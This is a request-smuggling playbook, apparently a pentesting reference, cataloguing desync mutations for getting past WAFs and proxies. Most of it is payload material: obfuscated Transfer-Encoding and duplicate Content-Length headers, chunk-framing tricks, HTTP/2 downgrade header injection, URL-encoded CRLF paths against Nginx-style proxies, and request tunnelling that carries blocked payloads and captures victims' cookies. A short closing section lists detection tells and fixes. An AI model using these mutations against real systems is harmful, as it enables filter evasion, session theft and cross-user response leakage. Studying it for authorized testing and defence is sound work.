# Desync-as-Bypass Playbook — `godmode-request-smuggling`

Desync is a premier bypass primitive: the front-end WAF/proxy inspects the *visible* request while the smuggled prefix reaches the back-end un-inspected. This file collects the obfuscations and mutations that (a) collapse a hardened/ambiguity-rejecting stack into an exploitable one, and (b) carry a blocked payload past a front-end filter. Each is paired with the defense it defeats and the observable it leaves. **Authorized scope, self-targeted PoCs only** — a careless live payload corrupts real traffic.

---

## 1. Transfer-Encoding obfuscation (defeat "we parse TE correctly")

| Mutation | Defeats | Note |
|---|---|---|
| `Transfer-Encoding:[space]chunked` / `[tab]chunked` | strict-equality header match | one tier trims, the other doesn't |
| leading-space folded `[space]Transfer-Encoding: chunked` | header-start detection | classic fold confusion |
| header-name split (`Transfer-Encoding[CRLF][space]: chunked`) | line-based parser | RFC-lax tier reassembles |
| duplicate `Transfer-Encoding: chunked` + `Transfer-Encoding: x` | last/first-wins divergence | collapses TE.TE |
| bare-CR `...chunked[CR]` / `\x0b` / `\x0c` before LF | whitespace normalization | some tiers treat as part of value |
| quoted `Transfer-Encoding: "chunked"` / case `cHuNkEd` | signature on literal `chunked` | value canonicalization gap |
| embedded-newline smuggle `X: X[LF]Transfer-Encoding: chunked` | header injection via value | front-end misses the second header |

## 2. Content-Length ambiguity

| Mutation | Defeats |
|---|---|
| both `Content-Length` and `Transfer-Encoding` present | a tier that "best-effort parses" instead of rejecting |
| duplicate `Content-Length` with different values | last/first-wins divergence |
| `Content-Length: +34` / leading zeros / whitespace | lenient numeric parsing |
| two **identical** valid `Content-Length` headers | tiers that de-duplicate vs tiers that fall back to length 0 (CL.0; Kettle, HTTP Terminator, 2026-08-05) |
| `Content-Type: multipart/byteranges` on a request | parsers that share response code and treat the body as self-delimiting (CL.0; same source) |
| HTTP/1.0 request line + `Transfer-Encoding: chunked` or `gzip` | tiers that ignore TE on 1.0 vs tiers that honour it (CL.0; same source) |

## 3. Chunk-framing mutations

```text
chunk-size with extension:  5c;foo=bar[CRLF]...        (extension ignored by one tier)
uppercase hex size:          5C vs 5c
trailing garbage after 0:    0[CRLF]X: Y[CRLF][CRLF]   (trailer confusion)
missing final CRLF / extra CRLF around the 0-chunk
```

## 4. HTTP/2 → HTTP/1 downgrade bypasses

```text
inject via header VALUE:   foo: bar[CRLF]Transfer-Encoding: chunked
inject via header NAME:    foo[CRLF]Transfer-Encoding: chunked: x
pseudo-header smuggling:   :path  /x HTTP/1.1[CRLF]Host: ...[CRLF]  (request-line injection)
lowercase-only HTTP/2 headers bypass HTTP/1-oriented signature rules entirely
```
Defeats: WAFs modelled on HTTP/1 text never see the post-downgrade framing; the tunnelled prefix is invisible to them.

## 5. CL.0 / 0.CL route selection (slip past body inspection)

```text
Pick a route the back-end treats as bodyless (static, redirect, OPTIONS, error handler, reserved
IIS device name). The WAF inspects the visible POST; the smuggled next-request line is never
body-inspected because the back-end never reads it as this request's body.
```

## 6. Expect-based framing split

```text
Expect: 100-continue (folded/obfuscated) + OPTIONS-with-body  -> CVE-2025-32094 class
Many WAFs don't model the 100-continue dance; the front/back disagreement forwards an
uninspected body as the next request.
```

## 6b. CRLF in the path at an Nginx-family proxy

```text
proxy_pass http://backend$uri;  ($uri is URL-decoded, so %0d%0a becomes a real CRLF upstream)
GET /%20HTTP/1.1%0d%0aTransfer-Encoding:%20chunked%0d%0aFoo:%20bar HTTP/1.1  -> header injection upstream
```
Defeats: front-end header normalisation and WAF rules that only inspect real request headers; the injected
`Transfer-Encoding` or `Expect` exists only on the upstream hop. Same patterns in OpenResty and Tengine.
Source: Stacey and Righi, "CRLF-powered desync attacks", 2026-08-05. Fix: no `$uri`/`$document_uri` in
`proxy_pass` or `return`.

## 7. Request tunnelling (carry a blocked payload to the back-end)

```text
Smuggle a complete inner request whose body/headers carry the payload the front-end WAF blocks.
The WAF sees only the benign outer request; the inner one reaches the origin unfiltered.
Combine with a reflecting endpoint to also capture the victim's Cookie/Authorization.
```

---

## Detection note (for the report)
Tells: a request carrying both `Content-Length` and `Transfer-Encoding`; duplicate `Content-Length` headers (even identical); request-side `multipart/byteranges`; `%0d%0a` in paths at an Nginx tier; obfuscated/duplicate/space-folded TE headers; CRLF bytes inside HTTP/2 header values post-downgrade; smuggled method/path lines that appear only in origin logs, never the edge's; back-end socket-timeout spikes; and one user's response served to another. The finding is the **front/back parsing disagreement** itself — name the exact tier and mutation. Remediation: HTTP/2 end-to-end (kill the downgrade), reject ambiguous framing at every tier rather than best-effort parsing, strip CRLF before downgrade, and verify body consumption on "bodyless" routes to close CL.0/0.CL.
